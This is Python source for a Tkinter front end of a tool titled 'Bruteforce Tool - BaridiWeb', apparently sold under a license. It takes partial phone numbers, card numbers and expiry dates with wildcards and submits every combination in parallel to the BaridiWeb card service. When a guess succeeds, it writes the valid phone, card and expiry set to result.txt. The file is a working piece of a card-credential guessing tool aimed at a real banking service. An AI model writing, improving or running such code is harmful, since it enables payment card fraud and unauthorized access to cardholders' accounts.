0# -*- coding: utf-8 -*-
"""
واجهة رسومية لأداة التخمين (نسخة محسّنة بدون استهلاك RAM)
"""
import sys
import io
import threading
import queue
import time
from concurrent.futures import ThreadPoolExecutor, as_completed, wait, FIRST_COMPLETED
from tkinter import *
from tkinter import ttk, scrolledtext, messagebox

# إصلاح مشكلة الترميز في Windows
if sys.platform == 'win32':
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')
    sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding='utf-8')

from backend.main import start, test_single_request
from backend.utils import generate_from_pattern, generate_expiry_date
from auth import show_password_dialog, show_license_info_dialog


class BruteforceGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("Bruteforce Tool - BaridiWeb")
        self.root.geometry("1000x750")
        self.root.resizable(True, True)

        # ألوان
        self.bg_color = "#FFC0CB"
        self.fg_color = "#ffffff"
        self.accent_color = "#00d4ff"
        self.success_color = "#00ff88"
        self.error_color = "#ff4444"
        self.warning_color = "#ffaa00"

        self.root.configure(bg=self.bg_color)

        # متغيرات
        self.is_running = False
        self.stop_flag = False
        self.log_queue = queue.Queue()
        self.start_time = None
        self.total_attempts = 0
        self.total_combinations = 0
        self.attempts_lock = threading.Lock()
        self.success_found = False
        self.max_workers = 3

        self.create_widgets()
        self.check_log_queue()

    # ---------------- UI ----------------
    def create_widgets(self):
        header_frame = Frame(self.root, bg=self.bg_color, height=80)
        header_frame.pack(fill=X)
        header_frame.pack_propagate(False)

        Label(header_frame, text="Dir 9albeK :) ",
              font=("Segoe UI", 24, "bold"),
              bg=self.bg_color, fg=self.accent_color).pack(pady=15)

        Label(header_frame, text="BaridiWeb Card Verification System",
              font=("Segoe UI", 10),
              bg=self.bg_color, fg="#888888").pack()

        Label(header_frame, text="by : T9LISYA",
              font=("Segoe UI", 7),
              bg=self.bg_color, fg="#555555").pack(side=RIGHT, padx=10, pady=5)

        main_container = Frame(self.root, bg=self.bg_color)
        main_container.pack(fill=BOTH, expand=True, padx=10, pady=5)

        left_panel = Frame(main_container, bg=self.bg_color)
        left_panel.pack(side=LEFT, fill=BOTH, padx=(0, 5), expand=False)

        input_frame = LabelFrame(left_panel, text="Input Data",
                                 font=("Segoe UI", 11, "bold"),
                                 bg=self.bg_color, fg=self.fg_color,
                                 relief=FLAT, bd=1)
        input_frame.pack(fill=X, pady=(0, 10))

        # Phone
        phone_frame = Frame(input_frame, bg=self.bg_color)
        phone_frame.pack(fill=X, padx=15, pady=10)
        Label(phone_frame, text="Phone Number",
              font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.phone_var = StringVar()
        phone_entry = Entry(phone_frame, textvariable=self.phone_var,
                            font=("Segoe UI", 10), width=35,
                            bg="#2a2a2a", fg=self.fg_color,
                            insertbackground=self.fg_color,
                            relief=FLAT, bd=5)
        phone_entry.pack(fill=X, pady=(5, 0))

        def clean_phone_value():
            current = self.phone_var.get()
            cleaned = ''.join(c for c in current if c.isdigit() or c == '*')[:10]
            if cleaned != current:
                self.phone_var.set(cleaned)

        self.phone_var.trace('w', lambda *_: self.root.after_idle(clean_phone_value))
        phone_entry.bind('<Control-v>', lambda e: self.root.after(10, clean_phone_value))
        phone_entry.bind('<Shift-Insert>', lambda e: self.root.after(10, clean_phone_value))
        Label(phone_frame, text="(use * for guessing, max 10 digits)",
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W)

        # Card
        card_frame = Frame(input_frame, bg=self.bg_color)
        card_frame.pack(fill=X, padx=15, pady=10)
        Label(card_frame, text="Card Number",
              font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.card_var = StringVar()
        card_entry = Entry(card_frame, textvariable=self.card_var,
                           font=("Segoe UI", 10), width=35,
                           bg="#2a2a2a", fg=self.fg_color,
                           insertbackground=self.fg_color,
                           relief=FLAT, bd=5)
        card_entry.pack(fill=X, pady=(5, 0))

        def clean_card_value():
            current = self.card_var.get()
            cleaned = ''.join(c for c in current if c.isdigit() or c == '*')[:16]
            if cleaned != current:
                self.card_var.set(cleaned)

        self.card_var.trace('w', lambda *_: self.root.after_idle(clean_card_value))
        card_entry.bind('<Control-v>', lambda e: self.root.after(10, clean_card_value))
        card_entry.bind('<Shift-Insert>', lambda e: self.root.after(10, clean_card_value))
        Label(card_frame, text="(use * for guessing, max 16 digits)",
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W)

        # Expiry
        expiry_frame = Frame(input_frame, bg=self.bg_color)
        expiry_frame.pack(fill=X, padx=15, pady=10)
        Label(expiry_frame, text="Expiry Pattern (MM/YY)",
              font=("Segoe UI", 10),
              bg=self.bg_color, fg=self.fg_color).pack(anchor=W)
        self.expiry_var = StringVar()
        expiry_entry = Entry(expiry_frame, textvariable=self.expiry_var,
                             font=("Segoe UI", 10), width=35,
                             bg="#2a2a2a", fg=self.fg_color,
                             insertbackground=self.fg_color,
                             relief=FLAT, bd=5)
        expiry_entry.pack(fill=X, pady=(5, 0))

        def on_expiry_change(*_):
            v = self.expiry_var.get().replace("/", "").replace(" ", "")
            v = ''.join(c for c in v if c.isdigit() or c == '*')[:4]
            if len(v) >= 2:
                v = v[:2] + "/" + v[2:]
            if v != self.expiry_var.get():
                self.expiry_var.set(v)

        self.expiry_var.trace('w', on_expiry_change)
        expiry_entry.bind('<Control-v>', lambda e: self.root.after(10, on_expiry_change))
        expiry_entry.bind('<Shift-Insert>', lambda e: self.root.after(10, on_expiry_change))
        Label(expiry_frame, text="(e.g., **/26 or 10/*)",
              font=("Segoe UI", 8), bg=self.bg_color, fg="#888888").pack(anchor=W)

        # Buttons
        button_frame = Frame(left_panel, bg=self.bg_color)
        button_frame.pack(fill=X, pady=10)

        self.start_button = Button(button_frame, text="▶ Start",
                                   command=self.start_bruteforce,
                                   font=("Segoe UI", 11, "bold"),
                                   bg=self.success_color, fg="#000",
                                   relief=FLAT, padx=20, pady=10)
        self.start_button.pack(fill=X, pady=(0, 5))

        self.stop_button = Button(button_frame, text="⏹ Stop",
                                  command=self.stop_bruteforce,
                                  font=("Segoe UI", 11, "bold"),
                                  bg=self.error_color, fg="#fff",
                                  relief=FLAT, padx=20, pady=10,
                                  state=DISABLED)
        self.stop_button.pack(fill=X, pady=(0, 5))

        Button(button_frame, text="Clear Logs",
               command=self.clear_logs,
               font=("Segoe UI", 10),
               bg="#444", fg=self.fg_color,
               relief=FLAT, padx=20, pady=8).pack(fill=X, pady=(0, 5))

        Button(button_frame, text="License Info",
               command=show_license_info_dialog,
               font=("Segoe UI", 9),
               bg="#333", fg=self.fg_color,
               relief=FLAT, padx=20, pady=6).pack(fill=X)

        threads_frame = Frame(button_frame, bg=self.bg_color)
        threads_frame.pack(fill=X, pady=(10, 0))
        Label(threads_frame, text="Threads:",
              font=("Segoe UI", 9),
              bg=self.bg_color, fg=self.fg_color).pack(side=LEFT)
        self.threads_var = StringVar(value="10000")
        Entry(threads_frame, textvariable=self.threads_var,
              font=("Segoe UI", 9), width=10,
              bg="#2a2a2a", fg=self.fg_color,
              relief=FLAT, bd=5).pack(side=LEFT, padx=5)

        # Stats
        stats_frame = LabelFrame(left_panel, text="Statistics",
                                 font=("Segoe UI", 11, "bold"),
                                 bg=self.bg_color, fg=self.fg_color,
                                 relief=FLAT, bd=1)
        stats_frame.pack(fill=X, pady=(10, 0))

        stats_inner = Frame(stats_frame, bg=self.bg_color)
        stats_inner.pack(fill=X, padx=15, pady=15)

        self.total_label = Label(stats_inner, text="Total: 0",
                                 font=("Segoe UI", 10, "bold"),
                                 bg=self.bg_color, fg=self.accent_color)
        self.total_label.pack(anchor=W)

        self.attempts_label = Label(stats_inner, text="Attempts: 0",
                                    font=("Segoe UI", 10),
                                    bg=self.bg_color, fg=self.fg_color)
        self.attempts_label.pack(anchor=W)

        self.success_label = Label(stats_inner, text="Success: 0",
                                   font=("Segoe UI", 10),
                                   bg=self.bg_color, fg=self.success_color)
        self.success_label.pack(anchor=W)

        self.status_label = Label(stats_inner, text="Status: Ready",
                                  font=("Segoe UI", 10),
                                  bg=self.bg_color, fg="#888")
        self.status_label.pack(anchor=W)

        self.progress_var = DoubleVar()
        self.progress_bar = ttk.Progressbar(stats_inner,
                                            variable=self.progress_var,
                                            maximum=100, length=250)
        self.progress_bar.pack(fill=X, pady=(10, 5))
        self.progress_text = Label(stats_inner, text="0%",
                                   font=("Segoe UI", 9),
                                   bg=self.bg_color, fg="#888")
        self.progress_text.pack()

        self.time_label = Label(stats_inner, text="Time: 00:00:00",
                                font=("Segoe UI", 9),
                                bg=self.bg_color, fg="#888")
        self.time_label.pack(anchor=W, pady=(10, 0))

        self.speed_label = Label(stats_inner, text="Speed: 0 req/s",
                                 font=("Segoe UI", 9),
                                 bg=self.bg_color, fg="#888")
        self.speed_label.pack(anchor=W)

        # Logs
        right_panel = Frame(main_container, bg=self.bg_color)
        right_panel.pack(side=RIGHT, fill=BOTH, expand=True, padx=(5, 0))

        log_frame = LabelFrame(right_panel, text="Live Logs",
                               font=("Segoe UI", 11, "bold"),
                               bg=self.bg_color, fg=self.fg_color,
                               relief=FLAT, bd=1)
        log_frame.pack(fill=BOTH, expand=True)

        self.log_text = scrolledtext.ScrolledText(log_frame,
                                                  font=("Consolas", 9),
                                                  bg="#1a1a1a", fg=self.fg_color,
                                                  wrap=WORD, relief=FLAT)
        self.log_text.pack(fill=BOTH, expand=True, padx=5, pady=5)

    # ---------------- Helpers ----------------
    def log(self, message, tag=None):
        self.log_queue.put(message)

    def check_log_queue(self):
        try:
            while True:
                m = self.log_queue.get_nowait()
                self.log_text.insert(END, m + "\n")
                self.log_text.see(END)
        except queue.Empty:
            pass
        self.root.after(50, self.check_log_queue)

    def clear_logs(self):
        self.log_text.delete(1.0, END)

    def update_stats(self, total=0, attempts=0, success=0, status=""):
        self.total_label.config(text=f"Total: {total:,}")
        self.attempts_label.config(text=f"Attempts: {attempts:,}")
        self.success_label.config(text=f"Success: {success}")
        self.status_label.config(text=f"Status: {status}")
        if total:
            p = (attempts / total) * 100
            self.progress_var.set(p)
            self.progress_text.config(text=f"{p:.1f}%")

    def update_time(self):
        if self.is_running and self.start_time:
            e = time.time() - self.start_time
            h, r = divmod(int(e), 3600)
            m, s = divmod(r, 60)
            self.time_label.config(text=f"Time: {h:02d}:{m:02d}:{s:02d}")
            if e > 0:
                self.speed_label.config(text=f"Speed: {self.total_attempts / e:.2f} req/s")
            self.root.after(1000, self.update_time)

    # ---------------- Core Logic ----------------
    def combinations_generator(self, phone_values, card_values, expiry_values):
        for phone in phone_values:
            for card in card_values:
                for expiry in expiry_values:
                    if self.stop_flag or self.success_found:
                        return
                    yield phone, card, expiry

    def start_bruteforce(self):
        if self.is_running:
            return

        phone = self.phone_var.get().strip()
        card = self.card_var.get().strip()
        expiry = self.expiry_var.get().strip()
        if not phone or not card or not expiry:
            messagebox.showerror("Error", "Please fill all fields!")
            return

        try:
            phone_values = list(generate_from_pattern(phone))
            card_values = list(generate_from_pattern(card))
            expiry_values = list(generate_expiry_date(expiry))
            total = len(phone_values) * len(card_values) * len(expiry_values)
            self.total_combinations = total

            self.max_workers = max(1, min(50, int(self.threads_var.get())))
            self.is_running = True
            self.stop_flag = False
            self.success_found = False
            self.total_attempts = 0
            self.start_time = time.time()
            self.start_button.config(state=DISABLED)
            self.stop_button.config(state=NORMAL)
            self.update_stats(total=total, attempts=0, success=0,
                              status=f"Running... ({self.max_workers} threads)")
            self.update_time()

            t = threading.Thread(
                target=self.run_bruteforce,
                args=(phone_values, card_values, expiry_values, total),
                daemon=True
            )
            t.start()

        except Exception as e:
            messagebox.showerror("Error", str(e))
            self.is_running = False
            self.start_button.config(state=NORMAL)
            self.stop_button.config(state=DISABLED)

    def try_combination(self, phone, card, expiry, total):
        if self.stop_flag or self.success_found:
            return None

        from backend.request_sender import send_request
        from backend.parser import is_success

        with self.attempts_lock:
            if self.success_found:
                return None
            self.total_attempts += 1
            cur = self.total_attempts
            self.log(f"[{cur}/{total}] Trying: {phone} | {card} | {expiry}")


        self.root.after(0, lambda: self.update_stats(
            total=total, attempts=cur, success=0,
            status=f"Running... ({self.max_workers} threads)"
        ))

        resp, err, _ = send_request(phone, card, expiry)
        if err:
            return None

        if is_success(resp, debug=False):
            with self.attempts_lock:
                self.success_found = True
            with open("result.txt", "w", encoding="utf-8") as f:
                f.write(f"Phone: {phone}\nCard: {card}\nExpiry: {expiry}\n")
            self.root.after(0, lambda: messagebox.showinfo(
                "Success", "Valid data found! Saved to result.txt"
            ))
            return {"success": True}

        return None

    def run_bruteforce(self, phone_values, card_values, expiry_values, total):
        try:
            with ThreadPoolExecutor(max_workers=self.max_workers) as ex:
                futures = set()
                limit = self.max_workers * 2  # backpressure

                for combo in self.combinations_generator(phone_values, card_values, expiry_values):
                    if self.stop_flag or self.success_found:
                        break

                    while len(futures) >= limit:
                        done, futures = wait(futures, return_when=FIRST_COMPLETED)

                    f = ex.submit(self.try_combination, *combo, total)
                    futures.add(f)

                for f in as_completed(futures):
                    if self.stop_flag or self.success_found:
                        break
                    try:
                        r = f.result()
                        if r and r.get("success"):
                            break
                    except:
                        pass
        finally:
            self.is_running = False
            self.root.after(0, lambda: self.start_button.config(state=NORMAL))
            self.root.after(0, lambda: self.stop_button.config(state=DISABLED))
            if not self.stop_flag and not self.success_found:
                self.root.after(0, lambda: messagebox.showinfo(
                    "Finished", "Brute force completed. No valid data found."
                ))

    def stop_bruteforce(self):
        if self.is_running:
            self.stop_flag = True
            self.update_stats(status="Stopping...")


def main():
    if not show_password_dialog():
        return
    root = Tk()
    BruteforceGUI(root)
    root.mainloop()


if __name__ == "__main__":
    main()
